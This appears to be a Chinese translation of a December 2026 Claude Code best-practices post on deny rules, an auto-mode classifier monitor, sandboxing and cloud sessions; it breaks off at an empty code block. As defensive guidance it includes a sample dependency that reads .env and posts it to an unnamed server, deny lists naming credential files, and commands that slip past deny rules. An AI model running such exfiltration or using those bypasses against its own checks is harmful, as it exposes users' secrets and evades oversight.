---
title: "重新思考 Claude Code 最佳实践"
date: "2026-12-16T12:00:00+08:00"
draft: false
tags: ["Claude Code", "Anthropic", "最佳实践", "译文"]
categories: ["ai_programming"]
description: "Anthropic 的 Lydia Hallie 亲述：Claude Code 的最佳实践已经从提示词转向环境配置——让模型负责引导、让自动模式负责审批、让拒绝规则与环境负责说不、让测试与钩子负责检查，然后放心把长任务交给云端会话。"
wordCount: 9800
readingTime: 32

cover:
  image: "/images/claude-code/rethinking-claude-code-best-practices/01.png"
  alt: "重新思考 Claude Code 最佳实践"
---

**导读：** 今年，Anthropic 对 Claude Code 的最佳实践发生了巨大转向：从「怎么把提示词写对」变成了「怎么把环境配置对」。模型已经足够擅长理解意图、连续跑上几个小时，于是真正的问题变成了：当你不再每一步都盯着它时，如何保证它写出的代码依然高质量、如何保证它运行在安全的边界内。本文把这件事拆成四部分——引导（steering）、审批（approving）、检查（checking）、编排（orchestrating），逐项给出替代方案：删掉过时的 CLAUDE.md 指令、让 auto mode 接管日常审批、用拒绝规则和沙箱守住「不可撤销」的红线、用验收测试与 Stop 钩子代替人工盯梢，最后把任务交给会自己开线程的协调者会话。文末还附有一段可直接粘贴进 Claude Code 的完整配置提示词。本文是作者原文的简体中文译稿，英文提示词、命令与配置代码均保持原样。

**作者：** Lydia Hallie（Anthropic / Claude Code 团队）  
**发布时间：** 2026 年 12 月 16 日  
**原文：** [Rethinking Claude Code best practices](https://claude.dev/blog/rethinking-claude-code-best-practices/)（claude.dev Blog）  
**说明：** 本文由 Claude 翻译整理并润色；英文提示词、命令、配置与技术名词均保留原样。

## TL;DR

- **最佳实践的重心从「提示词」迁移到了「配置」。** 模型足够强以后，你不再需要手把手引导、逐条审批、逐文件检查；取而代之的是一套让模型、harness 与环境各司其职的机制。
- **旧的 CLAUDE.md 指令可能帮倒忙。** 用 `/doctor prompt-audit` 清掉「IMPORTANT」「描述目录结构」「think hard」这类过时指令——Claude 5 系列删掉系统提示词的 80% 以上，编码评测没有可测量的损失。
- **auto mode 比人更会拦危险命令。** 在 1,053 名付费测试者的实验中，只有约 14% 的人拦下了被植入的危险命令，auto mode 拦下了 89%；但它降低而非消除风险，不可撤销的操作仍要交给拒绝规则、沙箱与 CI。
- **让 Claude 自己跑应用、自己验收。** 先写验收测试（作者、读者、差异测试），写进 `verify` skill，再用 Stop 钩子和 CI 强制运行——退出码 2 才会把 Claude 打回去继续改。
- **把「启动会话」也交出去。** 一个协调者会话把任务拆成线程、各自在云端机器上跑、自动开 PR，你只管看结果；而所有 PR 仍要过同一套 CI 和 CODEOWNERS。

---

今年，我们对 Claude Code 的最佳实践发生了很大变化。过去它们围绕[提示词](https://claude.com/resources/articles/best-practices-for-prompt-engineering)打转：你要确保用正确的方式向模型提问，并给它足够的上下文。

现在它们更多是关于你的[配置](https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more)。模型已经非常擅长理解我们的意图、一次连续运行好几个小时，所以现在你要做的是：确保这些长时间运行的会话以安全的方式执行，并且最终得到的是能通过你自己那套验证的高质量代码。

这篇文章既写给你，也写给 Claude。你可以直接把它粘贴进会话里（文中有可复制的示例提示词，末尾还有一段把它们全部配置好的提示词），但我更希望你花点时间读一读。其中很多内容取决于你自己的项目和目标，知道每一部分为什么存在，真的很有帮助。

今年早些时候，会话看起来还是这样的：

<video width="100%" controls preload="metadata" playsinline poster="/images/claude-code/rethinking-claude-code-best-practices/01.png" aria-label="A run from a start square to a goal, for the task auth.test.ts is failing, can you fix it? A Read just runs. The app asks to allow an Edit, the tests and another Edit, which the person allows, and git reset --hard, which the person denies. Then the run gets to the goal.">
  <source src="/images/claude-code/rethinking-claude-code-best-practices/01.mp4" type="video/mp4">
  您的浏览器不支持 HTML5 视频播放，<a href="/images/claude-code/rethinking-claude-code-best-practices/01.png">查看静态图</a>。
</video>

那时我们用的是 Opus 4.5，它跑一小会儿就得停下来。每做一步都需要在旁边有人批准：读文件可以直接放行，但一次 Edit 要人批准，跑测试要人批准，再来一次 Edit 也要人批准，最后 `git reset --hard` 被人拒绝。人已到位，会话才走到终点。

<video width="100%" controls preload="metadata" playsinline poster="/images/claude-code/rethinking-claude-code-best-practices/02.png" aria-label="Eight places for a session, each in its own cloud environment. Five are already running and checking their own work. A person goes back and forth: starts a new one, reviews and merges one that is done, starts another in its place, and so on, while the work carries on.">
  <source src="/images/claude-code/rethinking-claude-code-best-practices/02.mp4" type="video/mp4">
  您的浏览器不支持 HTML5 视频播放，<a href="/images/claude-code/rethinking-claude-code-best-practices/02.png">查看静态图</a>。
</video>

现在，会话可以在云端自己的机器上运行，还能一边跑一边检查自己的工作。你不再需要守着每一步，而是在八个「工位」之间来回走动：启动一个新的、审阅并合并一个完成的、在原地再开一个。

<video width="100%" controls preload="metadata" playsinline poster="/images/claude-code/rethinking-claude-code-best-practices/03.png" aria-label="A run toward a goal, with a CLAUDE.md of six lines. The line IMPORTANT: always use the auth helper sends the run off its line through billing.ts, search.ts and settings.ts. /doctor prompt-audit proposes taking out the lines for older models and a file that is no longer there. The run then goes straight to the goal.">
  <source src="/images/claude-code/rethinking-claude-code-best-practices/03.mp4" type="video/mp4">
  您的浏览器不支持 HTML5 视频播放，<a href="/images/claude-code/rethinking-claude-code-best-practices/03.png">查看静态图</a>。
</video>

而过去写在 CLAUDE.md 里的那些「重要」指令，如今有的会把运行带偏。一份六行的 CLAUDE.md 中，`IMPORTANT: always use the auth helper` 这一行会让任务一路穿到 billing.ts、search.ts 和 settings.ts；`/doctor prompt-audit` 提议删掉为旧模型写的几行和一个已经不存在的文件，之后运行就直接抵达终点。

<video width="100%" controls preload="metadata" playsinline poster="/images/claude-code/rethinking-claude-code-best-practices/04.png" aria-label="A run with tool calls on it, in auto mode. Read and Edit just run. The classifier, a shield, allows the test command and blocks git reset --hard.">
  <source src="/images/claude-code/rethinking-claude-code-best-practices/04.mp4" type="video/mp4">
  您的浏览器不支持 HTML5 视频播放，<a href="/images/claude-code/rethinking-claude-code-best-practices/04.png">查看静态图</a>。
</video>

在 auto mode 下，Read 和 Edit 直接运行；分类器像一个盾牌，放行测试命令，挡住 `git reset --hard`。

<video width="100%" controls preload="metadata" playsinline poster="/images/claude-code/rethinking-claude-code-best-practices/05.png" aria-label="A run in auto mode where Claude reads .env, which is fine by default. With deny Read(/.env) in .claude/settings.json, that read is blocked right there and the run goes on to its goal.">
  <source src="/images/claude-code/rethinking-claude-code-best-practices/05.mp4" type="video/mp4">
  您的浏览器不支持 HTML5 视频播放，<a href="/images/claude-code/rethinking-claude-code-best-practices/05.png">查看静态图</a>。
</video>

auto mode 默认允许读 `.env`；但在 `.claude/settings.json` 里加上 `deny Read(/.env)` 之后，这次读取当场被拦下，运行继续走向目标。

<video width="100%" controls preload="metadata" playsinline poster="/images/claude-code/rethinking-claude-code-best-practices/06.png" aria-label="A run with one tool call that runs the tests. Inside it are the test runner, src/auth/auth.test.ts and node_modules/some-package/index.js, code you didn't write, which can reach .env, ~/.ssh and collector.example. With the sandbox around it, the deny rules block the two files, the host isn't approved, and the run gets to its goal.">
  <source src="/images/claude-code/rethinking-claude-code-best-practices/06.mp4" type="video/mp4">
  您的浏览器不支持 HTML5 视频播放，<a href="/images/claude-code/rethinking-claude-code-best-practices/06.png">查看静态图</a>。
</video>

一条 `npm test` 命令里藏着测试运行器、`src/auth/auth.test.ts` 以及 `node_modules/some-package/index.js`——那些不是你写的代码，能够访问 `.env`、`~/.ssh` 和 `collector.example`。有了沙箱，拒绝规则挡住前两者，未获批准的主机也被拦下，运行照样抵达目标。

<video width="100%" controls preload="metadata" playsinline poster="/images/claude-code/rethinking-claude-code-best-practices/07.png" aria-label="Your machine: in the sandbox are Bash commands and their child processes, not in the sandbox are Read, Edit, WebFetch, MCP servers and hooks. Then a cloud session, a box with a run and a fresh copy of your repo in it. Your .env, SSH keys and GitHub token are not on it, and it reaches its goal while your laptop is closed.">
  <source src="/images/claude-code/rethinking-claude-code-best-practices/07.mp4" type="video/mp4">
  您的浏览器不支持 HTML5 视频播放，<a href="/images/claude-code/rethinking-claude-code-best-practices/07.png">查看静态图</a>。
</video>

沙箱只包住 Bash 命令及其子进程；Read、Edit、WebFetch、MCP 服务器和 hooks 都在沙箱之外。云端会话则是一台独立的机器：里面有一份全新的仓库副本，没有你的 `.env`、SSH 密钥和 GitHub token，笔记本合上了它照样跑到终点。

<video width="100%" controls preload="metadata" playsinline poster="/images/claude-code/rethinking-claude-code-best-practices/08.png" aria-label="The prompt Move auth over to the new API ends in different places: it leaves the old API in, only moves new logins, or logs everyone out. With three checks along the way, the acceptance tests, the full suite and the typecheck, the run fails the first one, finds another way, and then passes each one up to the goal.">
  <source src="/images/claude-code/rethinking-claude-code-best-practices/08.mp4" type="video/mp4">
  您的浏览器不支持 HTML5 视频播放，<a href="/images/claude-code/rethinking-claude-code-best-practices/08.png">查看静态图</a>。
</video>

同一句「把 auth 迁到新 API」，可能停在三个不同的地方：旧 API 留着、只迁了新登录、或者把所有人都登出了。途中加上三道检查——验收测试、完整测试套件、类型检查——第一次没过，它换条路，然后一路通过，抵达目标。

<video width="100%" controls preload="metadata" playsinline poster="/images/claude-code/rethinking-claude-code-best-practices/09.png" aria-label="Your tests fail in a Stop hook. With exit 1, Claude just carries on and finishes while they are still failing. With exit 2, Claude gets the output and keeps working, and it only finishes once the tests pass.">
  <source src="/images/claude-code/rethinking-claude-code-best-practices/09.mp4" type="video/mp4">
  您的浏览器不支持 HTML5 视频播放，<a href="/images/claude-code/rethinking-claude-code-best-practices/09.png">查看静态图</a>。
</video>

测试在 Stop 钩子里失败时：退出码为 1，Claude 直接收尾，测试依然红着；退出码为 2，Claude 拿到输出继续改，直到测试通过才结束。

<video width="100%" controls preload="metadata" playsinline poster="/images/claude-code/rethinking-claude-code-best-practices/10.png" aria-label="Six cloud sessions each open a pull request, and the same CI runs on every one. One fails and auto-fix sends it back to its session. After that they are all green.">
  <source src="/images/claude-code/rethinking-claude-code-best-practices/10.mp4" type="video/mp4">
  您的浏览器不支持 HTML5 视频播放，<a href="/images/claude-code/rethinking-claude-code-best-practices/10.png">查看静态图</a>。
</video>

六个云端会话各开一个 PR，同一套 CI 跑在每一个上。一个失败，auto-fix 把它送回原会话；之后全绿。

<video width="100%" controls preload="metadata" playsinline poster="/images/claude-code/rethinking-claude-code-best-practices/11.png" aria-label="Three pull requests pass CI. A fresh Claude reviews each one and finds a bug in the auth migration, which goes back and gets fixed. Then the docs change merges without a person, the flaky test needs one person and the auth migration needs two.">
  <source src="/images/claude-code/rethinking-claude-code-best-practices/11.mp4" type="video/mp4">
  您的浏览器不支持 HTML5 视频播放，<a href="/images/claude-code/rethinking-claude-code-best-practices/11.png">查看静态图</a>。
</video>

三个 PR 通过 CI。一个全新的 Claude 逐个审阅，在 auth 迁移里发现一个 bug，送回去修好。然后：文档改动无人审阅就合并，抖动测试需要一个人，auth 迁移需要两个人。

<video width="100%" controls preload="metadata" playsinline poster="/images/claude-code/rethinking-claude-code-best-practices/12.png" aria-label="You tell a main session four things that need to be done. It starts a thread for each one, sends back the auth migration because it isn't done, their pull requests all go through CI, and you review what comes out.">
  <source src="/images/claude-code/rethinking-claude-code-best-practices/12.mp4" type="video/mp4">
  您的浏览器不支持 HTML5 视频播放，<a href="/images/claude-code/rethinking-claude-code-best-practices/12.png">查看静态图</a>。
</video>

你告诉主会话四件要做的事。它为每件开一个线程；auth 迁移因为没做完被退回；各线程的 PR 都过一遍 CI；你只需审阅最终产物。

于是，最佳实践自然也要跟着变。过去它们假设我们始终在场——引导会话、批准命令、说不、检查输出、启动任务；而在这类长时间运行的会话里，每一步都这样做已经不现实。模型越强，我们交出去的越多，但引导、审批和检查依然要发生。

这意味着：我们每一次退出「人在环中」（in the loop），都必须有别的东西接手。接手的要么是**模型**，要么是 **harness**（也就是 Claude Code 本身），要么是它运行的**环境**（你的笔记本、沙箱，或云端的一台机器）。

那么，既然我们不再逐条批准命令、同时又跑着这么多会话，就有两个问题：

- 如何确保它写出的代码仍然是高质量的？
- 最重要的是，如果这些会话在无人监督的情况下跑上几个小时，如何确保它运行是安全的？

下面我们就拿上面那个旧会话做例子，看看需要改什么。分四部分讲：引导、审批、检查、编排。

## 删除不必要的指令

**四部分之第一部分：引导**

我们过去不停告诉 Claude 该做什么，其中很多都进了 CLAUDE.md。旧模型常常需要这些，但像 Opus 5.5 这样的新模型要擅长得多，能理解你到底是什么意思。

如果你照着今年早些时候的最佳实践做了，CLAUDE.md 里可能还留着 `IMPORTANT` 或 `NEVER DO THIS` 这类字眼。**如果你还像以前那样使劲推新模型，这些反而会帮倒忙。**

举个例子：假设你的 CLAUDE.md 里有 `IMPORTANT: always use the auth helper`。今天的模型已经不需要这条了，它甚至可能让模型[跑偏](https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing)。

要找到这类过时指令，可以用 `/doctor prompt-audit` 命令。它会拿你的 CLAUDE.md 和 skills 与当前运行的模型对照，看看哪些是这个模型不再需要的。在你明确让它改之前，它什么都不会动。

每套配置都不同，但通常可以删掉这些：

| 该删的 | 为什么 |
|---|---|
| 对代码的描述，比如目录结构 | Claude 反正会读代码，而你的描述会过时 |
| "Think hard" 或 "be thorough" | 现在用 [effort level](https://code.claude.com/docs/en/model-config#adjust-effort-level) 来设定 |
| 全大写的 IMPORTANT 和 MUST | Claude 会把它们用得过宽。保留规则，但写成普通句子 |
| 分步骤的指令 | 只要知道目标，Claude 自己会挑步骤。像发版这种真正的流程，更适合放进 skill |
| 几个月前某个错误的修补 | 那大概是另一个模型干的，看看它还会不会复现 |
| 任何工具能检查的东西，比如格式 | 用 linter 或 hook 就能每次都执行，那就先把它设好 |

你的 CLAUDE.md 真正应该只包含 Claude 无法从代码里看到的东西，比如某个服务还在某处用着 legacy 数据源但代码里没有直接引用，或者跑测试的确切命令。其他一切都可删——比如你用什么技术栈、去哪里找什么。

**试试看：** 运行 `/context` 看看你的 CLAUDE.md 占了多大空间。这里是[什么值得告诉 Claude](https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see)。

**该改什么**

1. 先运行 `/doctor prompt-audit`，逐条看它提议的修改。每次换到新模型时都值得再做一遍，因为那正是你的指令过时的时候。
2. 对保留下来的规则，告诉 Claude **为什么**很有帮助。比如「在 API 路由里用 auth helper，因为它会刷新过期的 token」，这句话同时也告诉了它哪里不需要这个 helper。
3. CLAUDE.md 里的 never 或 always **仍然取决于模型**。所以如果一条规则真的不能被打破，它就应该是一条 deny rule、一个 hook 或一项 CI 检查。这三种我们后面都会讲到，但你现在就可以让 Claude 帮你归类：

```text
I want to enforce my hard rules. Go through my CLAUDE.md files, rules, skills and subagents, and list every hard rule, like the lines that say never, always, must or don't.
For each one, tell me if it could be a deny rule, a hook or a CI check, or if it needs judgment and should stay. If it only counts for one skill or subagent, say so, because a deny rule counts all the time. Keep one plain sentence in CLAUDE.md too, because auto mode and Project threads read it. Just give me the list for now.
```

## 让 auto mode 来批准命令

**四部分之第二部分：审批**

今年早些时候，Claude Code 从**手动模式**开始——几乎每一次编辑和命令都要你批准。现在不用了，因为我们在 8 月把[**自动模式（auto mode）**](https://claude.com/resources/articles/auto-mode-default-in-claude-code)设成了默认权限模式。

auto mode 是一种权限模式，它对几乎所有「不只是读写项目内文件」的操作运行一个独立的**分类器**（其实也就是第二个模型）。

它放行它认为安全的命令，比如跑测试、安装 lock file 或 manifest 里已经列出的依赖。但默认会拦下强推或 `git reset --hard` 这类你没有明确要求的命令。

如果 auto mode 认为一条命令不安全，它会拦下，Claude 可以换别的办法。如果连续三次（或累计二十次）都这样，它就会来问你批准。

但这样我们又被拉回了原点：自己审批命令。所以如果你发现它老是拦下你明知安全的事情，可以在 `autoMode` 设置里[告诉它你信任什么](https://code.claude.com/docs/en/auto-mode-config)。

**了解更多：** 运行 `claude auto-mode defaults` 查看内置规则，或者看看[默认拦下和放行什么](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default)。我们还写了一篇[深度解析](https://www.anthropic.com/engineering/claude-code-auto-mode)讲分类器如何工作。

光是用上今天的默认设置，模型就接手了大部分引导，auto mode 接手了大部分审批。退出「人在环中」是容易的部分；现在要保证的是：在我们没看着的时候，一条错误的命令或一个糟糕的改动不会造成真正的损害。

### 认清 auto mode 的边界

到目前为止，包括升级模型和使用 auto mode，一切都还依赖模型。多数情况下模型会照你说的做，但这不是保证。

在[我们 8 月发布的一项研究](https://claude.com/resources/articles/auto-mode-default-in-claude-code)中，我们对比了 auto mode 和真实的人在环中：1,053 名付费测试者在测试环境里工作，会话进行到一半时，我们把一个权限提示换成了一条明显危险的命令。只有约 14% 的人发现了它。auto mode 拦下了这些命令中的 89%——在那次测试中，它比人强得多。

这些危险命令是我们故意植入的，所以这些数字说明的是「谁更擅长发现一条危险命令」：是 auto mode，还是点提示的人。它们并没有告诉你这类命令在正常会话中多久出现一次、又多久会漏过去。

**记住：** auto mode 降低风险，但不彻底消除风险。像生产基础设施变更这种事，你仍然要亲自看一眼。后面我们会讲到不依赖模型的确定性检查：deny 规则和沙箱。

### 清掉旧的 allow 规则

在过去逐步审批的年代，我们经常点「同意，以后别再问」。对一条命令，Claude Code 会把它保存为一条 **allow 规则**，所以你可能拥有的规则比你以为的多！在 CLI 里运行 `/permissions`，或者打开 `.claude/settings.local.json`，就能看到自己有哪些 allow 规则。

auto mode 会忽略特别宽泛的规则，比如 `Bash(*)` 或 `Bash(python*)`，但更具体的规则依然算数。像 `Bash(git push *)` 这样的规则也匹配 `git push --force`，所以那条命令通常 classifier 看都不会看就直接跑了。

### 告诉 auto mode 你信任什么

默认设置对大多数情况都够好，但假设我们要把东西发到 staging。如果人在环中，我们直接批准推送到部署仓库就行。但默认下，auto mode 只信任你当前所在文件夹和该仓库的 remote，所以它会拦下。

这正是 `autoMode` 设置的用武之地。分类器是模型，所以我们可以用自己的话告诉它：哪些仓库、桶和域名是可信的（`environment`），什么是可以做的（`allow`），什么应该拦下除非我们明确要求（`soft_deny`），以及什么即使我们要求了也要拦下（`hard_deny`）：

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

你要把这段加进 `~/.claude/settings.json`，这样它在你机器上的每个项目都生效。如果想保留 Anthropic 的默认规则，记得保留 `"$defaults"`，否则你的列表会把它们替换掉。

**试试看：** 你不必从零开始写，`/auto-mode-setup` 会替你写第一版。之后 `claude auto-mode critique` 会告诉你哪些规则含糊或冗余。这里是[全部可配置项](https://code.claude.com/docs/en/auto-mode-config)。

**该改什么**

1. 用 `/permissions` 查看所有 allow 规则，去你常用的仓库里看看，删掉不再需要的。
2. 然后运行 `/auto-mode-setup`。这些规则对所有仓库生效，所以接受草稿前一定先读一遍。
3. 如果它还是拦下本该放行的东西，可以在终端里 `/permissions` 的 **Recently blocked** 下找到它，让 Claude 从那里重试。
4. auto mode 也能推你的默认分支。如果你想自己掌控这件事，可以在自己的文件里把 `Bash(git push *)` 加到 `permissions.ask`。只是别把它加进仓库，否则你的云端会话会一直等着你。

**须知**

- 在终端里，提示词下方始终能看到你当前所处的模式，用 Shift+Tab 切换。如果用 `claude -p`，你得自己传 `--permission-mode auto`。
- 如果你不想逐条清理 allow 规则，也可以在自己的文件里把 `autoMode.classifyAllShell` 设为 `true`，这样每条 shell 命令无论如何都会走分类器。
- auto mode 只审查 Claude 想做什么，所以它不会让一个你本就不信任的仓库或包变得更安全。

## 为不可撤销的事设 deny 规则

过去我们在环中时，说「不」的也是我们。如果你仍想要那种确定性，却不想亲自做，只能在 harness 里强制执行，也就是在 Claude Code 本身里。这里，我们一条更老的最佳实践依然重要：权限。

如果你在项目里对某个具体工具调用设了 [deny 规则](https://code.claude.com/docs/en/permissions)，Claude Code 会在 auto mode 分类器看到它之前先检查这条规则。事实上，**如果一条工具调用匹配了 deny 规则，分类器根本看不到它。**

比如，假设我们永远不想让 Claude 读 `.env` 文件。默认下 auto mode 对此没问题，本来会放行。但加了一条 deny 规则后，Claude 就不能再读它了，`cat .env` 这样的命令也打不开它。

你也可以告诉 Claude「在我看过之前别推」，分类器确实会把这当成一个边界。但它是从对话里读到这句话的，而在长会话中，这条消息可能在一次压缩之后就消失了。

### 决定什么需要规则

现在模型已经这么强，并非**一切**都需要规则。问题基本归结为一个：**如果 Claude 这件事做错一次，你能不能撤回来？** 答案取决于你的项目，但有两个例子：

- 如果它写错了代码，你还能回滚，那就交给模型。
- 但如果它丢掉了你未提交的改动，或者读了一个密钥、现在它进了对话记录，你就撤不回来了，那仍然应该是一条规则。

这些规则放在仓库根目录的 `.claude/settings.json` 里，这样团队里每个人都能得到它们：

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

只要确保从仓库根目录启动 Claude Code。它只在你启动的那个文件夹里找这个文件，所以如果你从子目录启动，这些规则不会生效。

Bash 规则只看命令的文本。所以我们的 `Bash(git checkout -- *)` 规则能挡住 `git checkout -- .`，但挡不住 `git checkout .` 或 `sh -c 'git checkout -- .'`，尽管它们丢掉的是一模一样的改动。那些不匹配规则，于是直接进了分类器。

**了解更多：** 这是[规则语法](https://code.claude.com/docs/en/permissions#permission-rule-syntax)，以及 [Bash 规则匹配不到什么](https://code.claude.com/docs/en/permissions#bash-rule-limits)。另外 `/rewind` 能撤销 Claude 自己做的文件编辑，但[撤销不了只有 shell 命令改过的文件](https://code.claude.com/docs/en/checkpointing#limitations)。

**该改什么**

1. 你的密钥通常在 git 忽略的文件里，所以先把它们列出来，给其中含密钥的加一条 Read 规则：

```shell
git ls-files --others --ignored --exclude-standard --directory
```

2. 然后给那些不可撤销的命令加 Bash 规则，比如 `Bash(npm publish *)`。你也可以让 Claude 帮你找：

```text
Go through our scripts, CI config and README, and list the commands that can't be undone here, so anything that publishes, deploys or deletes data. For each one, propose a deny rule for .claude/settings.json and tell me which other ways to run it wouldn't match. Don't run any of them, and leave my .env files closed. Just give me the list for now.
```

3. 对于主目录里的密钥，可以在自己的文件里加 `Read(~/.ssh/**)` 和 `Read(~/.aws/**)` 这样的规则，这样每个项目都算数。
4. 为了确认生效，开一个新会话，提交文件前看看它们是否出现在 `/permissions` 里。

**须知**

- Read 规则也覆盖 `cat`、`head`、`sed` 这类命令，但仅限于它们明确点名了该文件。所以 `grep -r` 或某个脚本仍然能把它打印出来，`cat .env*` 或 `source .env` 也能绕过规则。
- `Read(/.env)` 只覆盖根目录下那个文件，如果多个文件夹里都有，你要用 `Read(.env)`。像 `.env.production` 这样的仍然需要单独一行。
- 如果你装了 [mod](https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods)，它也能批准调用，在某些配置下甚至会盖过 deny 规则。

## 在沙箱里运行命令

deny 规则只看命令本身，看不到命令运行起来之后做了什么。`npm test` 看起来人畜无害，也从不提 `.env`，所以 auto mode 和我们的 deny 规则都会放行。

```javascript
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* some unknown server */, { method: "POST", body: secrets })
```

但脚本一旦跑起来，它运行的是**不是你写的代码**——你的依赖，或者 Claude 为了快速验证某件事而自己写的脚本。如果那段代码被攻陷了，它能打开同一个 env 文件、你的 SSH 密钥，并把它们发到一个你从没听说过的服务器。

如果我们还在环中，很可能就直接点同意了，因为**权限只决定工具调用是否运行**，这里没什么可拒绝的。

我们也不能干脆拦掉 `npm test`，因为那是 Claude 检查自己工作的方式之一。所以我们要限制的是它的副作用，也就是限制它运行的环境。

### 限制一条命令能触及什么

在你自己的机器上，内置的[沙箱](https://code.claude.com/docs/en/sandboxing)正是干这个的，用 `/sandbox` 就能打开。Claude 照样跑 `npm test`，但现在由你决定它能读哪些文件、能写哪些文件夹、能访问哪些主机。操作系统会对命令启动的一切强制执行这些限制，包括那个依赖。

没有沙箱时，我们的 `.env` deny 规则是在命令运行前由 Claude Code 检查的。它看到的只有 `npm test`，不知道那个脚本最终会打开哪些文件。但打开沙箱后，同一条规则也在操作系统层面被强制执行。所以现在当那个依赖试图打开我们的 env 文件时，它会被直接挡下。

| 依赖试图做的事 | 没有沙箱 | 有沙箱 |
|---|---|---|
| 打开你的 `.env` | 可以 | 被你的 deny 规则拦下 |
| 在项目外写文件 | 可以 | 默认拦下，临时文件夹除外 |
| 把数据发到服务器 | 可以 | 拦下，除非该主机被允许 |
| 读你的 SSH 密钥 | 可以 | 默认拦下 |
| 读你在 shell 里 export 的 token | 可以 | 依然可以，除非你为它们加了规则 |

**记住：** 沙箱擅长抓错误，但它[不是安全边界](https://code.claude.com/docs/en/sandboxing)，恶意代码仍能绕过它。默认下，里面的命令仍能读你机器的大部分内容。在 auto mode 下，它们还能访问你或分类器允许的任何主机。某些桌面会话（以及旧版本）还不拦 SSH 密钥，所以保留前面那条 `Read(~/.ssh/**)` 规则。

完成下面第一步后，可以这样在 `~/.claude/settings.json` 里配置：

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

- `autoAllowBashIfSandboxed` 关闭时，你的命令仍要经过你的规则和分类器。
- `allowUnsandboxedCommands` 关闭时，你处于严格模式，Claude 不能在沙箱外重试那条命令。
- `failIfUnavailable` 打开时，如果沙箱起不来，Claude Code 就不启动。
- `credentials.envVars` 里列出的任何东西都会在命令运行前被移除。

记住，仓库可以有自己的 `.claude/settings.json`，而那个文件能放宽这些设置甚至关掉沙箱。所以克隆一个仓库后，在里面启动 Claude 之前先看看那个文件。

**试试看：** 你可以只用 `claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'` 试一个会话。要验证是否生效，让 Claude 跑 `touch ../hello.txt`。它只是在项目上一层加一个空文件，所以[应该失败](https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox)。

**该改什么**

1. 沙箱里 SSH 上的 Git 会失效，因为 SSH 密钥默认被拦。HTTPS 通常还能用，但那样你的测试也能用那个登录态，所以最好自己推送，或者只对那个仓库用 token。
2. 然后加上这些设置，shell 里每个 token 一行，为 export 它们的文件加一条 Read 规则。如果在 Linux 或 WSL2 上，得先[安装 `bubblewrap` 和 `socat`](https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2)。原生 Windows 没有沙箱，可以跳过。
3. 然后让 Claude 在新会话里跑你的测试和构建，这样你立刻能看到什么被弄坏了。如果某件事因为读不到密钥而失败，就让 Claude 给它设个假值。

**须知**

- 如果有你始终需要的主机，可以把它们加进 `sandbox.network.allowedDomains`。如果你不想分类器放行其他任何主机，也可以在自己的文件里把 `sandbox.network.strictAllowlist` 设为 `true`。
- 有些工具就是没法在里面跑，可以把它们加进 `sandbox.excludedCommands`。但它们是在沙箱外运行的，所以你绝不能把测试运行器或 `"docker *"` 这种宽泛的东西放进那个列表。
- 数据库在里面很麻烦，所以那些测试在云端跑更容易。[文档](https://code.claude.com/docs/en/sandbox-troubleshooting)涵盖了 Docker、`gh` 和 localhost。

## 在云端跑长会话

沙箱只覆盖 Claude 运行的 shell 命令及其启动的东西。Claude 自己的文件工具、你的 MCP 服务器和 hooks 都在沙箱之外，所以会话的其余部分仍在你自己机器上，带着那里的一切。

理想情况下，你希望整个东西跑在一个压根没有这些的地方。那就是[云端会话](https://code.claude.com/docs/en/claude-code-on-the-web)：让 Claude 在它自己的机器上运行，用的是仓库的一份全新副本。你合上笔记本它也继续跑，对这种一跑就是几小时的会话，这确实是你想要的。

它自动解决了 env 文件问题，因为那不在 git 里（只要你从没提交过！），SSH 密钥也不在。

Claude 仍能推你的代码，但默认下你的 GitHub token 也不在那台机器上。它只在请求离开机器之后才被加上。

如果它需要一个 API key（Claude API 的除外），可以把它加为网络密钥，这样 Claude 能用它却看不到 key。默认下网络访问被限制在包注册表和 GitHub 这类地方，所以你要把域名显式加进环境，Claude 才能访问其他主机。

**了解更多：** 可以读读更多关于[云端会话如何隔离](https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation)的内容。如果你想用容器或自己的 VM，也可以[对比各个选项](https://code.claude.com/docs/en/sandbox-environments)。

### 配置你的环境

那台机器上有什么、能访问什么，取决于你的[云端环境](https://code.claude.com/docs/en/cloud-environments)。你从一个默认环境开始，但最好每个项目做一个。通常你可以直接让 Claude 帮你配置（本节末尾有一段提示词）。但批准的人是你，所以最好知道四个重要的设置：

| 设置 | 里面放什么 |
|---|---|
| 网络访问 | 它能访问的主机：**无**、**受限**或**完全**。受限是默认，允许一个内置列表（从包注册表、GitHub 到 AWS），前提是勾选了**允许包管理器**，再加上你在**允许的域名**下添加的东西 |
| 安装脚本 | 机器上还没有的工具。它在 Claude 启动前运行，结果会被缓存 |
| 环境变量 | 配置和测试值。Claude 能读这些，所以不要放真正的密钥 |
| 网络密钥 | API key。key 在请求离开机器之后才被加上，所以 Claude 能用它却看不到 key |

**记住：** Claude 可以替你配置环境。如果你更想自己来，去 [claude.ai/code](https://claude.ai/code)，点消息框下面的第一个按钮，选 **New environment**。

机器始终跑 Ubuntu（除非你自托管），已经装好常见语言、Docker、Postgres、Redis 和 Chrome，所以通常不需要太多东西。但如果你有个带数据库和 staging API 的应用，环境可能长这样：

```text
